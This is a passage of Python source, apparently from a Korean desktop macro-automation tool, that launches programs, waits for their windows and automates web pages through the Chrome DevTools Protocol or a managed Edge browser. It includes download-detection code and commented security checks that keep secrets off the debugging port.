                # 인자가 있으면 셸을 거치지 않고 직접 띄운다. 인자는 **적은 글 그대로** 넘긴다 - 예전엔 낱말로 나눴다가
                # 다시 합치면서 "C:\새 폴더\a.txt"의 따옴표가 \"로 바뀌어 프로그램이 파일을 못 찾았다(2027-01-02).
                # 변수 값 끝에 딸려 온 줄바꿈은 인자를 나누는 빈칸으로 본다(예전과 같다).
                subprocess.Popen(f'"{path}" ' + re.sub(r"[\r\n]+", " ", args).strip())
            else:
                # 인자가 없으면 os.startfile이 낫다 - 문서·폴더·바로가기도 열 수 있다.
                os.startfile(path)
            self._last_input_window = None   # 새로 켠 프로그램이 다음 입력을 받는다 - 앞 단계의 창과 맞대지 않는다
            if self.update_status:
                self.update_status(f"▶️ 실행: {os.path.basename(shown_path) or shown_path}")
        except Exception as e:
            # 여기서 멈추지 않고 알리기만 한다. 프로그램이 이미 켜져 있어서 실패하는 경우가
            # 흔한데, 그때 매크로 전체를 세우면 오히려 더 나쁘다.
            self._step_failed(action, f"'{name}' 실행 실패: {shown_path}",
                                 self._secret_safe_error(e) if secret_used else e,
                                 once_key=f"launch_fail_{name}")
            return
        if wait_plan:
            found = self._wait_for_launched_window(action, name, wait_plan)
            if found and found.get("hwnd"):
                # 다음 '창 안에서'가 같은 제목의 창 여럿 중 **방금 연 창**을 고르게 적어 둔다(r3b#19: '메모장'으로 묶으면 원래 열려
                # 있던 내 메모에 입력하고 저장할 수 있었다 - 맞는 창이 여럿이면 맨 앞 창을 썼다).
                launched = self.__dict__.setdefault("_launched_hwnds", [])
                launched.append(int(found["hwnd"]))
                del launched[:-8]

    LAUNCH_WINDOW_POLL_SECONDS = 0.2
    # 제목을 정했는데 그 창이 실행 전부터 떠 있었으면, 새 창이 뜨는지 이만큼 먼저 본 뒤 그 창을 받아들인다
    # (이미 켜져 있던 프로그램은 새 창 없이 그 창을 앞으로 내기만 한다).
    LAUNCH_EXISTING_WINDOW_GRACE_SECONDS = 1.5
    LAUNCH_WAIT_MAX_SECONDS = 600.0

    def _launch_wait_plan(self, action, name):
        """프로그램 실행의 '창 표시 대기' 준비. 기다리지 않는 액션(옛 매크로 전부)은 None.

        예전엔 실행은 켜기만 하고 창을 기다리는 길이 사이클 창 바인딩뿐이라, '메모장을 열고 뜨면 쓰기'에 숨은 설정을
        켜고 사이클을 둘로 나눠야 했다(2026-11-09 처음 쓰는 사람 시험 r3b). 리허설은 프로그램을 켜지 않으니 기다리지 않는다."""
        try:
            wait = float(action.get("wait_window") or 0)
        except (TypeError, ValueError):
            wait = 0.0
        if wait <= 0 or self.dry_run:
            return None
        wait = min(wait, self.LAUNCH_WAIT_MAX_SECONDS)
        title = self._expand_placeholders(action.get("wait_title") or "", label=name).strip()
        own = os.getpid()
        before = {w["hwnd"] for w in window_utils.find_windows("", exclude_pid=own)}
        existing = {w["hwnd"] for w in window_utils.find_windows(title, exclude_pid=own)} if title else set()
        return {"wait": wait, "title": title, "before": before, "existing": existing,
                "foreground": window_utils.foreground_window(), "own": own}

    def _wait_for_launched_window(self, action, name, plan):
        """새로 뜬 창(또는 제목에 정한 글이 든 창)이 보일 때까지 기다린다. 정지·일시정지·백그라운드 감시는 그대로 먹고
        (_interruptible_poll_sleep), 일시정지한 동안은 시간을 세지 않는다(_now). 끝내 안 뜨면 그 단계의 실패다 -
        '실패하면'(on_error)이 멈추기면 여기서 멈춘다. 찾은 창(dict)을 돌려준다."""
        wait, title = plan["wait"], plan["title"]
        what = f"'{title}' 창" if title else "새 창"
        if self.update_status:
            self.update_status(f"🪟 '{name}': {what}이 표시되기를 기다립니다(최대 {wait:g}초)")
        started = self._now()
        deadline = started + wait
        while self.is_running and self._now() < deadline:
            self._interruptible_poll_sleep(self.LAUNCH_WINDOW_POLL_SECONDS)
            if title:
                found = window_utils.find_windows(title, exclude_pid=plan["own"])
                fresh = [w for w in found if w["hwnd"] not in plan["existing"]]
                if fresh:
                    return fresh[0]
                if found and self._now() - started >= self.LAUNCH_EXISTING_WINDOW_GRACE_SECONDS:
                    # 그 제목의 창이 실행 전부터 있었다 - 다른 문서일 수 있으니 조용히 넘기지 않는다(r3b#19).
                    self._warn_step(
                        f"'{name}': '{title}' 창이 실행 전부터 열려 있었습니다 - 새 창이 아니라 열려 있던 창을 사용합니다"
                        f" (열려 있던 다른 문서일 수 있습니다: {found[0]['title']})",
                        RuntimeError("window existed before launch"), once_key=f"launch_existing_window:{name}")
                    return found[0]
                continue
            now = window_utils.find_windows("", exclude_pid=plan["own"])
            fresh = [w for w in now if w["hwnd"] not in plan["before"]]
            if fresh:
                return fresh[0]
            # 이미 켜져 있던 프로그램은 새 창을 만들지 않고 있던 창을 앞으로 낸다 - 맨 앞 창이 바뀌었으면 뜬 것으로 본다.
            fg = window_utils.foreground_window()
            if fg and fg != plan["foreground"]:
                front = [w for w in now if w["hwnd"] == int(fg)]
                if front:
                    return front[0]
        if not self.is_running:
            return None
        self._step_failed(action, f"'{name}': {what}이 {wait:g}초 안에 표시되지 않았습니다",
                          TimeoutError("프로그램은 켰지만 창을 찾지 못했습니다"),
                          once_key=f"launch_no_window:{name}")
        return None

    # ── 🌐 웹페이지 조작 (CDP) ──────────────────────────────────────
    #
    # 웹은 화면을 눈으로 찾아 클릭하는 방식이 가장 안 맞는 곳이다. 버튼이 스크롤에 따라
    # 움직이고, 광고가 자리를 밀고, 같은 페이지도 창 크기마다 배치가 달라진다. 대신
    # **브라우저에게 직접 물어보면** 그런 흔들림이 전부 사라진다.
    #
    # 기존 CDP 경로는 websockets만 사용한다. backend=managed로 명시한 액션은 별도의
    # Playwright 실행기로 간다. 옛 매크로를 묵시적으로 새 방식으로 바꾸지 않는다.
    #
    # **사용자의 평소 크롬을 몰래 열지 않는다.** 디버깅 포트가 열린 브라우저는 그 PC의
    # 아무 프로그램이나 붙어서 로그인된 세션과 쿠키를 읽을 수 있다. 그래서 Ornel은
    # **이미 열려 있는 디버깅 브라우저에 붙기만 하고**, 못 붙으면 조용히 대신 띄우는
    # 대신 "이렇게 띄우세요"를 알려준다(별도 프로필 폴더를 쓰는 명령을 준다).
    BROWSER_OPS = ("goto", "click", "fill", "read", "wait_for", "exists", "eval", "wait_download")
    # 이 중 **결과를 돌려주는 것들.** 나머지에 변수를 달면 담길 값이 없다.
    # 값을 실제로 돌려주는 쪽이 엔진이므로 기준을 여기 둔다 - backend/server가
    # 이것을 가져다 쓰고, 시험이 둘이 같은지 지킨다.
    BROWSER_OPS_RETURN_VALUE = ("read", "exists", "eval", "wait_download")
    # 사용자에게 보여줄 이름. **영어 op 이름은 화면 어디에도 안 나온다** -
    # 안내에 "eval"이라고 쓰면 사용자는 그게 무엇인지 찾을 수가 없다.
    BROWSER_OP_LABELS = {"goto": "주소 이동", "click": "클릭", "fill": "입력",
                         "read": "텍스트 읽기", "wait_for": "나타날 때까지 대기",
                         "exists": "있는지 확인", "eval": "스크립트 실행", "wait_download": "파일 받기 대기"}
    # 받는 중인 파일(Edge·Chrome·Firefox가 붙이는 꼬리) - 다 받은 것만 '받은 파일'로 본다.
    DOWNLOAD_PARTIAL_SUFFIXES = (".crdownload", ".partial", ".part", ".tmp", ".download")
    OFFICE_LOCK_PREFIX = "~$"        # 오피스가 문서를 여는 동안 만드는 잠금 파일(~$보고서.xlsx)
    WINDOWS_FOLDER_FILES = ("desktop.ini", "thumbs.db")     # Windows가 폴더마다 만드는 파일
    BROWSER_DEFAULT_PORT = 9222
    BROWSER_POLL = 0.25
    BROWSER_CALL_TIMEOUT = 15.0

    # 브라우저에게 물어볼 때 쓰는 조각들. 선택자는 JSON으로 넣으므로 따옴표·역슬래시가
    # 들어 있어도 문법이 깨지지 않는다(직접 이어 붙이면 `it's` 하나에 터진다).
    _JS_CLICK = """(() => {
        const el = document.querySelector(%s);
        if (!el) return {found: false};
        if (el.matches(':disabled')) return {found: true, problem: 'disabled'};
        el.scrollIntoView({block: 'center'});
        el.click();
        return {found: true};
    })()"""
    # 입력: 값을 넣을 수 없는 것(체크 상자·버튼·편집 칸)은 problem으로 알린다 - 아무 일도 없이 성공으로 남았다. 목록에 없는
    # 값이면 고른 것을 되돌린다. React는 칸마다 value를 가로채 마지막 값을 기억해 두고, 신호가 왔을 때 그 값과 같으면
    # 무시한다(react-dom inputValueTracking) - 원래의 setter로 넣어야 값이 바뀐 것을 안다.
    _JS_FILL = """(() => {
        const el = document.querySelector(%s);
        if (!el) return {found: false};
        const tag = el.tagName, text = %s, before = el.value;
        if (!('value' in el) || ['BUTTON', 'LI', 'OPTION', 'METER', 'PROGRESS'].includes(tag)
            || (tag === 'INPUT' && ['checkbox', 'radio', 'file', 'button', 'submit', 'reset', 'image'].includes(el.type)))
            return {found: true, problem: 'not_text'};
        el.focus();
        const proto = {INPUT: HTMLInputElement, TEXTAREA: HTMLTextAreaElement}[tag];
        if (proto) Object.getOwnPropertyDescriptor(proto.prototype, 'value').set.call(el, text);
        else el.value = text;
        if (text && el.value === '' && (tag === 'INPUT' || tag === 'SELECT')) {
            if (tag === 'SELECT') el.value = before;
            return {found: true, problem: tag === 'SELECT' ? 'no_option' : 'bad_value'};
        }
        el.dispatchEvent(new Event('input', {bubbles: true}));
        el.dispatchEvent(new Event('change', {bubbles: true}));
        return {found: true};
    })()"""
    # 읽기: li의 value는 순번(0), button의 value는 보통 빈 글이라 보이는 글을 읽는다.
    _JS_READ = """(() => {
        const el = document.querySelector(%s);
        if (!el) return {found: false};
        return {found: true, text: (el.value !== undefined && el.value !== null && !['LI', 'BUTTON'].includes(el.tagName))
                ? String(el.value) : (el.innerText || el.textContent || '')};
    })()"""
    # 대상은 있지만 하지 못한 까닭(_JS_CLICK·_JS_FILL의 problem)
    _JS_PROBLEMS = {
        "disabled": "비활성 상태라 클릭할 수 없습니다.",
        "not_text": "텍스트 입력란이 아니라 입력할 수 없습니다(체크 상자·버튼 등).",
        "no_option": "목록 상자에 이 값이 없습니다(화면에 보이는 이름이 아니라 value 값을 입력하세요).",
        "bad_value": "이 칸에 맞지 않는 값입니다(숫자·날짜 칸은 쉼표·단위 없이, 날짜는 2027-01-31처럼 입력하세요).",
    }
    _JS_EXISTS = "(() => ({found: !!document.querySelector(%s)}))()"

    @staticmethod
    def _js_literal(text):
        """글자를 자바스크립트 리터럴로. **직접 이어 붙이지 않는 유일한 이유**는
        `it's`나 역슬래시 하나에 문법이 통째로 터지기 때문이다.

        ensure_ascii=False로 두는 것은 한글 선택자·입력값이 `\\uc548\\ub155`이 되지
        않게 하기 위해서다 - 그렇게 되면 실패 기록을 읽어도 무엇을 찾으려 했는지 모른다.
        CDP는 UTF-8 JSON을 주고받으므로 그대로 보내도 된다."""
        import json
        return json.dumps(str(text), ensure_ascii=False)

    def _close_browser_connection(self):
        conn = getattr(self, "_cdp_conn", None)
        if not conn:
            return
        try:
            conn[2].close()
        except Exception:
            pass
        self._cdp_conn = None

    def _get_managed_browser_runner(self):
        runner = getattr(self, "_managed_browser_runner", None)
        if runner is None:
            from backend.managed_browser import ManagedBrowserRunner
            runner = ManagedBrowserRunner()
            self._managed_browser_runner = runner
        return runner

    @staticmethod
    def _managed_browser_error_is_soft(exc):
        # Playwright의 TimeoutError는 파이썬 내장 TimeoutError가 아니라 이름만 같다.
        if isinstance(exc, (LookupError, ValueError)) or type(exc).__name__ == "TimeoutError":
            return True
        # 그 밖의 Playwright 오류(Error)는 창이 닫혔거나 켜지 못한 것만 창을 버린다 - 선택자 문법 오류·연결 실패에도
        # 창을 닫아, '계속 진행'이면 다음 액션이 빈 새 창에서 돌았다.
        text = str(exc).lower()
        return type(exc).__name__ == "Error" and not any(
            sign in text for sign in ("has been closed", "connection closed", "crashed", "launch"))

    def _get_app_browser(self):
        browser = getattr(self, "app_browser", None)
        if browser is None:
            raise RuntimeError("RUNNIVE 안 브라우저를 사용할 수 없는 실행입니다(화면이 없는 실행일 수 있습니다).")
        return browser

    def _close_managed_browser(self):
        runner = getattr(self, "_managed_browser_runner", None)
        self._managed_browser_runner = None
        if runner is not None:
            # 정지를 눌렀으면 받던 파일이 끝나기를 기다리지 않고 닫는다(마지막까지 돌고 끝난 실행은 기다린다).
            runner.keep_waiting = lambda: not self._condition_stop_event.is_set()
            runner.close()
            self._report_downloads(runner)

    def _browser_note(self, text, cancelled=False):
        """🌐 웹페이지가 스스로 한 일(알림·확인 창, 새 탭)을 실행 기록에 남긴다. 확인 창이 취소됐으면 문제로 센다."""
        if cancelled and not self.dry_run:
            self._note_run_issue("error", "browser_dialog", text)
        if self.update_status:
            self.update_status(f"{'⚠️' if cancelled else '🌐'} {text}")

    def _report_downloads(self, runner):
        """📥 관리형 Edge가 받은 파일을 알리고, 마지막 받은 파일 경로를 `${받은 파일}`에 넣는다(4차 점검 A9)."""
        pop = getattr(runner, "pop_saved_downloads", None)
        earlier = getattr(runner, "earlier_downloads", None) or ()
        runner.earlier_downloads = ()
        for path in (pop() if callable(pop) else []):
            if str(path).startswith("(받지 못함"):
                self._note_run_issue("error", "download_failed", f"웹에서 파일을 받지 못했습니다 {path}")
                if self.update_status:
                    self.update_status(f"⚠️ 웹에서 파일을 받지 못했습니다 {path}")
                continue
            self.variables["받은 파일"] = path
            self._mark_variable_changed("받은 파일")
            if path in earlier:             # 지금 액션이 아니라 앞 액션이 받은 파일이다
                self._earlier_download = (self._last_browser_op_at, path)
            else:
                self._last_download = (time.time(), path)
            if self.update_status:
                self.update_status(f"📥 파일을 받았습니다: {path}  (${{받은 파일}}에 경로)")

    def _downloads_folder(self):
        runner = getattr(self, "_managed_browser_runner", None)
        folder = getattr(runner, "download_dir", None) if runner is not None else None
        return folder or window_utils.downloads_folder()

    def _browser_wait_download(self, action, label, backend):
        """📥 파일 받기 기다리기(4차 점검 A9). 앞 단계의 '보고서 받기' 클릭은 받기가 끝나길 기다리지 않는다 - 이 단계가
        받은 파일이 생길 때까지 기다려 경로를 `${받은 파일}`(과 고른 변수)에 넣는다. 관리형 Edge는 받기 신호를 기다리고,
        앱 안 브라우저·디버깅 브라우저는 '다운로드' 폴더에 앞 웹 단계 뒤로 생긴 **다 받은** 파일을 기다린다."""
        timeout = self._browser_timeout(action)
        op_at = getattr(self, "_last_browser_op_at", None)
        since = op_at or time.time()
        # 앞의 '파일 받기 대기'가 이미 준 파일은 그 뒤에 웹 액션이 더 있었으면 다시 주지 않는다 - 1초 여유(since - 1) 때문에
        # 바로 이어 누른 두 번째 받기에 첫 파일 경로가 나왔다. 웹 액션 없이 대기만 거듭하면 예전처럼 같은 파일이다.
        claimed = getattr(self, "_claimed_download", None)
        given = claimed[1] if claimed and claimed[0] != op_at else None
        path = claim = None

        def saved_now():
            last = getattr(self, "_last_download", None)
            return last if last and last is not given and last[0] >= since - 1 else None
        try:
            claim = saved_now()                     # 앞 웹 단계가 이미 받아 저장했다
            if claim is None and backend == "managed":
                # 앞앞 액션이 받은 파일만 있으면(받기 → 로그아웃 → 대기) 방금 액션이 또 받는지 잠깐 본 뒤 그 파일을 쓴다.
                earlier = getattr(self, "_earlier_download", None)
                if not earlier or earlier[0] != op_at or earlier is given:
                    earlier = None
                if earlier is None or getattr(self, "_last_browser_op", None) in ("click", "goto", "fill"):
                    runner = self._get_managed_browser_runner()
                    runner.wait_download(timeout=min(timeout, 5.0) if earlier else timeout,
                                         should_continue=self._this_run_check())
                    self._report_downloads(runner)
                claim = saved_now() or earlier
            if claim is not None:
                path = claim[1]
            elif backend != "managed":
                path = self._wait_new_file(self._downloads_folder(), since, timeout, given)
                claim = self._file_mark(path)
        except MacroTriggerException:
            raise
        except Exception as exc:
            self._browser_failed(action, label, "wait_download", exc)
            return
        if not self.is_running:
            return
        if not path:
            self._browser_failed(action, label, "wait_download", LookupError(
                f"{timeout:g}초 안에 받은 파일이 없습니다(다운로드 폴더: {self._downloads_folder()}). "
                "앞 액션이 받기 버튼을 눌렀는지, 제한 시간이 넉넉한지 확인하세요."))
            return
        self._claimed_download = (op_at, claim)
        self.variables["받은 파일"] = path
        self._mark_variable_changed("받은 파일")
        var_name = str(action.get("var_name") or "").strip()
        if var_name:
            self.variables[var_name] = path
            self._mark_variable_changed(var_name)
        if self.update_status:
            self.update_status(f"📥 받은 파일: {path}")

    @staticmethod
    def _file_mark(path):
        """같은 이름으로 다시 받은 파일과 가르는 표시."""
        try:
            st = os.stat(path)
        except (OSError, TypeError):
            return None
        return path, st.st_mtime_ns, st.st_size

    def _wait_new_file(self, folder, since, timeout, skip=None):
        """폴더에 since 뒤로 생긴, 다 받은(꼬리가 없고 크기가 두 번 연속 같은) 가장 최근 파일. 없으면 None.
        skip: 이미 준 파일(_file_mark)."""
        deadline = self._now() + timeout
        last_size = {}
        while self.is_running:
            self._check_global_duration()
            newest = None
            try:
                names = os.listdir(folder)
            except OSError:
                names = []
            partial = {os.path.splitext(n)[0] for n in names if n.lower().endswith(self.DOWNLOAD_PARTIAL_SUFFIXES)}
            for name in names:
                if (name.lower().endswith(self.DOWNLOAD_PARTIAL_SUFFIXES) or name in partial
                        or name.startswith(self.OFFICE_LOCK_PREFIX)):
                    continue
                full = os.path.join(folder, name)
                try:
                    st = os.stat(full)
                except OSError:
                    continue
                if not os.path.isfile(full) or max(st.st_mtime, st.st_ctime) < since - 1:
                    continue
                if skip is not None and (full, st.st_mtime_ns, st.st_size) == skip:
                    continue
                if newest is None or st.st_mtime > newest[1]:
                    newest = (full, st.st_mtime, st.st_size)
            if newest is not None:
                if last_size.get(newest[0]) == newest[2]:
                    return newest[0]
                last_size[newest[0]] = newest[2]
            if self._now() >= deadline:
                return None
            self._sleep_with_check(0.5, False)
        return None

    def _cdp_page_target(self, port, url_filter):
        """디버깅 포트에서 다룰 **페이지 탭** 하나를 고른다.

        확장 프로그램·서비스워커도 목록에 섞여 나오므로 type == "page"만 본다."""
        import requests

        try:
            response = requests.get(f"http://127.0.0.1:{port}/json/list", timeout=3)
            response.raise_for_status()
            targets = response.json()
        except Exception as exc:
            raise ConnectionError(
                f"디버깅 브라우저({port}번 포트)에 붙지 못했습니다. "
                f"브라우저를 디버깅 모드로 먼저 켜 주세요 — 도움말의 명령을 그대로 사용하면 됩니다."
            ) from exc

        pages = [t for t in targets
                 if t.get("type") == "page" and t.get("webSocketDebuggerUrl")]
        if url_filter:
            wanted = url_filter.casefold()
            matched = [t for t in pages if wanted in str(t.get("url", "")).casefold()]
            if not matched:
                raise LookupError(f"주소에 '{url_filter}'가 든 탭을 찾지 못했습니다.")
            pages = matched
        if not pages:
            raise LookupError("다룰 수 있는 탭이 없습니다(브라우저에 페이지를 하나 열어 주세요).")
        self._check_cdp_socket_url(pages[0].get("webSocketDebuggerUrl"), port)
        return pages[0]

    @staticmethod
    def _check_cdp_socket_url(url, port):
        """디버깅 포트가 알려 준 연결 주소가 **이 PC의 같은 포트**일 때만 붙는다(보안 점검 M5, 2026-11-05).

        브라우저가 꺼져 있는 사이 다른 프로그램(다른 Windows 계정 포함)이 그 포트를 먼저 열면 Chrome인 척 답할 수 있다.
        예전엔 그 답의 webSocketDebuggerUrl을 그대로 따라가 웹 입력값을 그쪽으로 보냈고, 주소를 PC 밖으로 돌려도 몰랐다."""
        from urllib.parse import urlsplit
        try:
            parts = urlsplit(str(url or ""))
            same = (parts.scheme == "ws" and (parts.hostname or "").lower() in ("127.0.0.1", "localhost")
                    and parts.port == int(port))
        except ValueError:
            same = False
        if not same:
            raise ConnectionError(
                f"{port}번 포트의 응답이 이 PC의 같은 포트가 아닌 곳으로 연결하라고 해서 붙지 않았습니다. "
                f"디버깅 브라우저가 아닌 다른 프로그램이 그 포트를 사용하고 있을 수 있습니다.")

    def _cdp_carries_secret(self, action):
        """옛 방식(디버깅 포트) 웹 단계에 🔐 자격증명·비밀 입력이 들어가는가. 그 포트는 이 PC의 다른 프로그램도 붙을 수
        있어서 비밀을 보내지 않는다 - 관리형 Edge 창·앱 안 브라우저는 Ornel이 직접 연 창이라 괜찮다(보안 점검 M5)."""
        # 그 동작이 보내는 칸만 본다 - 동작을 바꾼 뒤 남은 옛 칸(쓰지 않는다)이 실행을 막지 않게.
        op = action.get("op") or "click"
        sent = {"goto": ("url",), "eval": ("script",), "fill": ("selector", "value")}.get(op, ("selector",))
        for key in (*sent, "url_filter"):
            for match in PLACEHOLDER_RE.finditer(str(action.get(key) or "")):
                name = match.group(1).strip()
                if name.startswith(SECRET_PREFIX) or name in (getattr(self, "_run_secret_inputs", None) or ()):
                    return True
        return False

    def _cdp_connection(self, action, label):
        """페이지에 붙은 연결. 같은 실행 안에서는 다시 쓴다(붙는 데만 수백 ms 걸린다)."""
        from websockets.sync.client import connect

        port = self._int_or(action.get("port"), self.BROWSER_DEFAULT_PORT)
        url_filter = self._expand_placeholders(
            action.get("url_filter") or "", label=label).strip()

        cached = getattr(self, "_cdp_conn", None)
        if cached and cached[0] == port and cached[1] == url_filter:
            return cached[2]
        self._close_browser_connection()

        target = self._cdp_page_target(port, url_filter)
        connection = connect(target["webSocketDebuggerUrl"],
                             open_timeout=5, close_timeout=2,
                             max_size=8 * 1024 * 1024)
        self._cdp_conn = (port, url_filter, connection)
        self._cdp_message_id = 0
        return connection

    def _cdp_send(self, connection, method, params=None):
        """CDP 명령 하나. **응답을 끝까지 기다리지 않는 일이 없게** 시간 제한을 둔다 -
        브라우저가 멈추면 매크로도 함께 멈추고 F10까지 막힌다(명령 실행과 같은 선)."""
        import json

        self._cdp_message_id = getattr(self, "_cdp_message_id", 0) + 1
        message_id = self._cdp_message_id
        connection.send(json.dumps(
            {"id": message_id, "method": method, "params": params or {}}))

        deadline = self._now() + self.BROWSER_CALL_TIMEOUT
        while True:
            remaining = deadline - self._now()
            if remaining <= 0:
                raise TimeoutError(f"브라우저가 '{method}'에 응답하지 않았습니다.")
            # 요청하지 않은 이벤트(Page.loadEventFired 등)가 섞여 오므로 내 id가
            # 붙은 응답이 올 때까지 흘려보낸다.
            raw = connection.recv(timeout=remaining)
            try:
                payload = json.loads(raw)
            except Exception:
                continue
            if payload.get("id") != message_id:
                continue
            if payload.get("error"):
                raise RuntimeError(payload["error"].get("message") or str(payload["error"]))
            return payload.get("result") or {}

    def _cdp_evaluate(self, connection, expression):
        """페이지에서 식을 계산해 **값**을 돌려준다."""
        result = self._cdp_send(connection, "Runtime.evaluate", {
            "expression": expression,
            "returnByValue": True,
            "awaitPromise": True,
        })
        details = result.get("exceptionDetails")
        if details:
            text = ((details.get("exception") or {}).get("description")
                    or details.get("text") or "페이지에서 오류가 발생했습니다.")
            raise RuntimeError(str(text).splitlines()[0])
        return (result.get("result") or {}).get("value")

    def _browser_control(self, action):
        import json

        label = action.get("name") or "브라우저"
        op = action.get("op") or "click"
        backend = action.get("backend") or "cdp"
        self._last_browser_error = None   # 리허설이 결과를 가르는 데 쓴다(_dry_run_browser_step)
        self._browser_login_hint = None   # 실패한 페이지가 로그인 화면처럼 보이면 그 이유(_browser_login_probe)
        if op not in self.BROWSER_OPS:
            self._step_failed(action, f"'{label}': 알 수 없는 브라우저 동작입니다: {op}",
                                 ValueError(op), once_key=f"browser_op:{op}")
            return
        if backend not in ("cdp", "managed", "app"):
            self._browser_failed(action, label, op, ValueError(f"알 수 없는 브라우저 방식: {backend}"))
            return
        if op == "wait_download":
            self._browser_wait_download(action, label, backend)
            return
        if op == "goto":
            # 세 방식(디버깅·관리형·앱 안) 모두 여기를 지난다 - file:// 로 PC 파일을 읽는 길을 막는다(web_url_refusal).
            try:
                refusal = web_url_refusal(self._expand_placeholders(action.get("url") or "", label=label))
            except Exception as exc:
                self._browser_failed(action, label, op, exc)
                return
            if refusal:
                self._browser_failed(action, label, op, ValueError(refusal))
                return
        self._last_browser_op = op
        self._last_browser_op_at = time.time()      # 📥 '파일 받기 기다리기'는 이 뒤에 생긴 파일만 본다

        # 관리형과 앱 안 브라우저는 같은 규칙(ManagedBrowserRunner.run)으로 돈다 - 차이는 창이
        # 따로 뜨느냐, Ornel 안에 비치느냐뿐이다.
        semantic = backend in ("managed", "app")
        if backend == "cdp" and self._cdp_carries_secret(action):
            refusal = ValueError(
                "디버깅 브라우저(이전 방식) 액션에는 🔐 비밀번호·비밀 입력을 사용하지 않습니다 - 그 포트는 이 PC의 다른 프로그램도 "
                "접속할 수 있습니다. 이 액션을 🧭 RUNNIVE가 여는 Edge 창이나 🌐 앱 안 브라우저로 변경해 주세요.")
            refusal.secret_safe = True      # 값을 펼치기 전에 만든 고정 문구라 감출 것이 없다
            self._browser_failed(action, label, op, refusal)
            return
        try:
            selector = self._expand_placeholders(
                (action.get("target_value") if semantic else action.get("selector")) or "",
                label=label).strip()
            value = (self._expand_placeholders(action.get("value") or "", label=label, secret_inputs=True)
                     if op == "fill" else "")       # 다른 동작으로 바꾼 뒤 남은 입력값이 실행을 막지 않게
            if backend == "managed":
                runner = self._get_managed_browser_runner()
                runner.on_note = self._browser_note
            elif backend == "app":
                runner = self._get_app_browser()
                runner.on_note = self._browser_note
            else:
                connection = self._cdp_connection(action, label)
        except Exception as exc:
            self._browser_failed(action, label, op, exc)
            return

        try:
            if semantic:
                timeout = self._browser_timeout(action)
                found, result = runner.run(
                    op=op, target_kind=action.get("target_kind"), target_value=selector,
                    target_role=action.get("target_role"), value=value,
                    url=self._expand_placeholders(action.get("url") or "", label=label),
                    timeout=timeout, should_continue=self._this_run_check())
                self._report_downloads(runner)
            else:
                found, result = self._run_browser_op(connection, op, selector, value, action)
        except MacroTriggerException:
            # 흐름 제어는 실패가 아니다. 전체 실행 제한시간·일시중지 해제 후 정지가
            # 이 길로 올라오는데, 여기서 삼키면 **매크로가 멈추지 않고 계속 간다**
            # (그리고 "브라우저 작업에 실패했습니다"라는 틀린 진단까지 남는다).
            if backend == "managed":
                self._close_managed_browser()
            elif backend == "cdp":
                self._close_browser_connection()
            raise
        except Exception as exc:
            # 연결이 끊겼을 수 있다(탭이 닫혔거나 브라우저가 꺼졌거나). 다음 액션이
            # 죽은 연결을 다시 쓰지 않도록 버린다.
            if semantic and self.is_running:
                self._browser_login_probe(runner)
            if backend == "app":
                # 앱 안 브라우저는 사용자가 보고 있는 화면이라 **닫지 않는다.** F10으로 멈춘 것은
                # 실패가 아니므로 실패로 남기지도 않는다.
                if not self.is_running:
                    return
            elif backend == "managed":
                # 관리형은 버리는 것이 곧 **창을 닫는 것**이다 - 다음 액션은 빈 새 창에서
                # 시작한다. "팝업 있으면 닫기(실패해도 계속)"가 빗나갈 때마다 보던 페이지를
                # 잃으면 안 되므로, 못 찾음·시간 초과·잘못된 입력은 브라우저가 멀쩡하다는
                # 뜻으로 보고 그대로 둔다.
                # 로그인 화면이면 닫지 않는다 - 사람이 그 창에서 로그인하고 '다시 시도'를 누를 수 있게.
                if not self._managed_browser_error_is_soft(exc) and not self._browser_login_hint:
                    self._close_managed_browser()
            else:
                self._close_browser_connection()
            self._browser_failed(action, label, op, exc)
            return

        if not found:
            if semantic and self.is_running:
                self._browser_login_probe(runner)
            self._browser_failed(
                action, label, op,
                LookupError(f"'{selector}'에 맞는 것을 페이지에서 찾지 못했습니다."))
            return

        if semantic and op == "exists" and not result and self.is_running:
            # '있나 확인'은 없으면 0을 돌려줄 뿐 실패가 아니다. 그런데 로그인이 풀려 로그인 화면이 떠 있으면
            # 그 0은 "없다"가 아니라 "볼 수 없었다"다 - 그대로 두면 "새 메일 있나?"가 조용히 '없음' 갈래로 갔다.
            self._browser_login_probe(runner)
            if self._browser_login_hint:
                self._browser_failed(
                    action, label, op,
                    LookupError(f"'{selector}'이(가) 있는지 확인하지 못했습니다(로그인 화면)."))
                return

        var_name = str(action.get("var_name") or "").strip()
        if var_name and op not in self.BROWSER_OPS_RETURN_VALUE:
            # 파일 액션과 같은 사정이다. 이동·클릭·입력·기다리기는 돌려줄 값이 없는데,
            # 변수를 달아 두면 아무 말 없이 옛 값 그대로 남는다. 사용자는 결과가 담긴
            # 줄 알고 그 변수로 조건을 거는데 그 조건은 영영 안 바뀐다.
            self._warn_step(
                f"'{label}'의 '{self.BROWSER_OP_LABELS.get(op, op)}' 동작은 저장할 결과가"
                f" 없어 변수 '{var_name}'은 그대로 둡니다 (결과가 나오는 동작: "
                + ", ".join(self.BROWSER_OP_LABELS.get(o, o)
                            for o in self.BROWSER_OPS_RETURN_VALUE) + ")",
                ValueError(op), once_key=f"browser_novalue_var:{label}:{op}")
        elif var_name and result is not None:
            self.variables[var_name] = result
            self._mark_variable_changed(var_name)
        if self.update_status:
            op_labels = {"goto": "이동", "click": "클릭", "fill": "입력", "read": "읽기",
                         "wait_for": "대기", "exists": "확인", "eval": "실행", "wait_download": "받은 파일"}
            where = (self._expand_placeholders(action.get("_display_target") or "", label=label).strip()
                     or selector or self._expand_placeholders(action.get("url") or ""))
            where = shown_text(where)
            self.update_status(f"🌐 브라우저 {op_labels.get(op, op)}: {where}")

    def _run_browser_op(self, connection, op, selector, value, action):
        """(찾았는가, 변수에 담을 값)."""
        import json

        if op == "goto":
            url = self._expand_placeholders(action.get("url") or "").strip()
            if not url:
                raise ValueError("이동할 주소가 비어 있습니다.")
            result = self._cdp_send(connection, "Page.navigate", {"url": url})
            if result.get("errorText"):
                raise RuntimeError(str(result["errorText"]))
            return True, None

        if op == "eval":
            script = self._expand_js(action.get("script") or "", label=action.get("name") or "스크립트 실행")
            if not script.strip():
                raise ValueError("실행할 스크립트가 비어 있습니다.")
            outcome = self._cdp_evaluate(connection, script)
            return True, self._browser_value(outcome)

        if not selector:
            raise ValueError("다룰 대상의 선택자(CSS)가 비어 있습니다.")
        quoted = self._js_literal(selector)

        if op == "exists":
            outcome = self._cdp_evaluate(connection, self._JS_EXISTS % quoted)
            # 있고 없고가 곧 답이라 "못 찾음"이 실패가 아니다. 1/0 숫자로 담는다.
            return True, 1.0 if (outcome or {}).get("found") else 0.0

        if op == "wait_for":
